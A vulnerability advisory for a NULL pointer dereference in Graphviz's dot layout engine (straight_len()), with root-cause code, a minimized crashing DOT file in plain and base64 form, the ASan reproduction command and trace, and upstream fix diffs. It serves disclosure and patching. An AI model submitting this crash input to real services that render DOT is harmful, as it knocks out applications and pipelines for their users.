# Graphviz: NULL Pointer Dereference in `straight_len()`

- **Advisory ID:** MCSAID-2025-031
- **CVE ID:** [CVE-2025-71495](https://www.cve.org/CVERecord?id=CVE-2025-71495)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** NULL pointer dereference leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-476: NULL Pointer Dereference](https://cwe.mitre.org/data/definitions/476.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains a NULL pointer dereference in the edge routing of the `dot` layout engine. `straight_len()` (`lib/dotgen/dotsplines.c`) counts how many vertically aligned virtual nodes follow a node by repeatedly stepping to the head of the node's first outgoing edge, without checking that the node has an outgoing edge. A graph that uses unrecognized record ports together with `concentrate=true` inside a cluster produces a chain that ends in a node without outgoing edges, and the next step dereferences a NULL pointer.

A crafted DOT file of about 300 bytes is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates. The result is a denial of service. The fault is a read through a NULL pointer, so no memory corruption or information disclosure is expected from this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself enables the relevant code path with the `concentrate=true` attribute. The reproducer is 312 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

While routing a regular (inter-rank) edge, `make_regular_edge()` uses `straight_len()` to detect runs of vertically aligned virtual nodes that can be drawn as a straight segment:

`lib/dotgen/dotsplines.c` ([Graphviz 16.1.0, lines 2030–2047](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/dotsplines.c#L2030-L2047)):

```c
/* returns count of vertically aligned edges starting at n */
static int straight_len(node_t *n) {
  int cnt = 0;
  node_t *v;

  v = n;
  while (1) {
    v = aghead(ND_out(v).list[0]);
    if (ND_node_type(v) != VIRTUAL)
      break;
    if (ND_out(v).size != 1 || ND_in(v).size != 1)
      break;
    if (ND_coord(v).x != ND_coord(n).x)
      break;
    cnt++;
  }
  return cnt;
}
```

Each iteration reads `ND_out(v).list[0]` and passes it to `aghead()`. The function assumes that every node on the chain has at least one outgoing edge. When `v` has none, `ND_out(v).list[0]` is NULL and `aghead(NULL)` dereferences it.

The reproducer declares record-shaped nodes and refers to ports that do not exist (`node ..., port 0 unrecognized`), with `concentrate=true` set and some of the nodes inside a cluster. After edge concentration the chain followed by `straight_len()` reaches a node without outgoing edges.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_25.dot`, reported in [#2765](https://gitlab.com/graphviz/graphviz/-/issues/2765)):

```dot
digraph{concentrate=true;node[shape=record]{0[0=""]}[0=""][0=""]{0[0=""]}subgraph cluster{0[]Ho0er0tra0eTo0top[label="|<Target>"]}Ho0erTo0light[]Ho0er0tra0eTo0top:0->Ho0er0est:0Ho0er0tra0eTo0top:Target->Ho0er0est:0Ho0er0tra0eTo0top:0->Ho0erTo0light:0Ho0er0tra0eTo0top:Target->Ho0er0est:0Ho0erTo0light->Ho0er0est}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_25.dot <<'EOF'
ZGlncmFwaHtjb25jZW50cmF0ZT10cnVlO25vZGVbc2hhcGU9cmVjb3JkXXswWzA9IiJdfVswPSIi
XVswPSIiXXswWzA9IiJdfXN1YmdyYXBoIGNsdXN0ZXJ7MFtdSG8wZXIwdHJhMGVUbzB0b3BbbGFi
ZWw9Inw8VGFyZ2V0PiJdfUhvMGVyVG8wbGlnaHRbXUhvMGVyMHRyYTBlVG8wdG9wOjAtPkhvMGVy
MGVzdDowSG8wZXIwdHJhMGVUbzB0b3A6VGFyZ2V0LT5IbzBlcjBlc3Q6MEhvMGVyMHRyYTBlVG8w
dG9wOjAtPkhvMGVyVG8wbGlnaHQ6MEhvMGVyMHRyYTBlVG8wdG9wOlRhcmdldC0+SG8wZXIwZXN0
OjBIbzBlclRvMGxpZ2h0LT5IbzBlcjBlc3R9
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_25.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_25.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_25.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_25.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_25.dot splits into two tokens
Warning: node Ho0er0tra0eTo0top, port 0 unrecognized
Warning: node Ho0erTo0light, port 0 unrecognized
Warning: node Ho0er0tra0eTo0top, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
Warning: node Ho0er0est, port 0 unrecognized
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019186==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x6152aa8cb64f bp 0x7ffc55f88cd0 sp 0x7ffc55f86fd0 T0)
==2019186==The signal is caused by a READ memory access.
==2019186==Hint: address points to the zero page.
    #0 0x6152aa8cb64f in straight_len /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:2075
    #1 0x6152aa8cb64f in make_regular_edge /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:1819
    #2 0x6152aa8cb64f in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:425
    #3 0x6152aa8d9e73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #4 0x6152aa8b9884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #5 0x6152aa8ba896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #6 0x6152aa8ba896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #7 0x6152aa9ee408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #8 0x6152aa8b7834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #9 0x792c70a2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #10 0x792c70a2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #11 0x6152aa8b7604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:2075 in straight_len
==2019186==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The first fix stops the walk when a node has no outgoing edge:

```diff
--- a/lib/dotgen/dotsplines.c
+++ b/lib/dotgen/dotsplines.c
@@ -2033,7 +2033,7 @@ static int straight_len(node_t *n) {
   node_t *v;
 
   v = n;
-  while (1) {
+  while (ND_out(v).size > 0) {
     v = aghead(ND_out(v).list[0]);
     if (ND_node_type(v) != VIRTUAL)
       break;
```

The second makes the caller handle the case in which the subsequent straight-path computation consequently yields no edge:

```diff
--- a/lib/dotgen/dotsplines.c
+++ b/lib/dotgen/dotsplines.c
@@ -1827,6 +1827,12 @@ static void make_regular_edge(graph_t *g, spline_info_t *sp, path *P,
       free(ps);
       e = straight_path(ND_out(hn).list[0], sl, &pointfs);
       recover_slack(segfirst, P);
+      if (e == NULL) {
+        LIST_FREE(&boxes);
+        LIST_FREE(&pointfs);
+        LIST_FREE(&pointfs2);
+        return;
+      }
       segfirst = e;
       tn = agtail(e);
       hn = aghead(e);
```

The 16.1.1 changelog lists it as: "Using invalid ports no longer causes crashes in dot routing. #2765".

- Upstream fix: [`5649d079c50b`](https://gitlab.com/graphviz/graphviz/-/commit/5649d079c50b9511c0ea34d1ea30893afd83ecc5) – dotgen straight_len: fix: anticipate a lack of output edges
- Upstream fix: [`a79e42588351`](https://gitlab.com/graphviz/graphviz/-/commit/a79e425883513420323269e15acbaba80c8c5ea7) – dotgen make_regular_edge: fix: anticipate 'straight_path' returning null
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2765)
- 2026-10-30 – Fixes committed upstream (`5649d079`, `a79e4258`); issue #2765 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71495 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2765 – AddressSanitizer: SEGV lib/dotgen/dotsplines.c:2075 in straight_len](https://gitlab.com/graphviz/graphviz/-/issues/2765)
- Upstream fix: [dotgen straight_len: fix: anticipate a lack of output edges](https://gitlab.com/graphviz/graphviz/-/commit/5649d079c50b9511c0ea34d1ea30893afd83ecc5)
- Upstream fix: [dotgen make_regular_edge: fix: anticipate 'straight_path' returning null](https://gitlab.com/graphviz/graphviz/-/commit/a79e425883513420323269e15acbaba80c8c5ea7)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71495](https://www.cve.org/CVERecord?id=CVE-2025-71495)
- VulnCheck advisory: [Graphviz before 16.1.1 NULL Pointer Dereference via straight_len](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-null-pointer-dereference-via-straight-len)
- Marlink Cyber Security Advisory: [MCSAID-2025-031](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-031-graphviz-null-pointer-dereference-straight-len.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
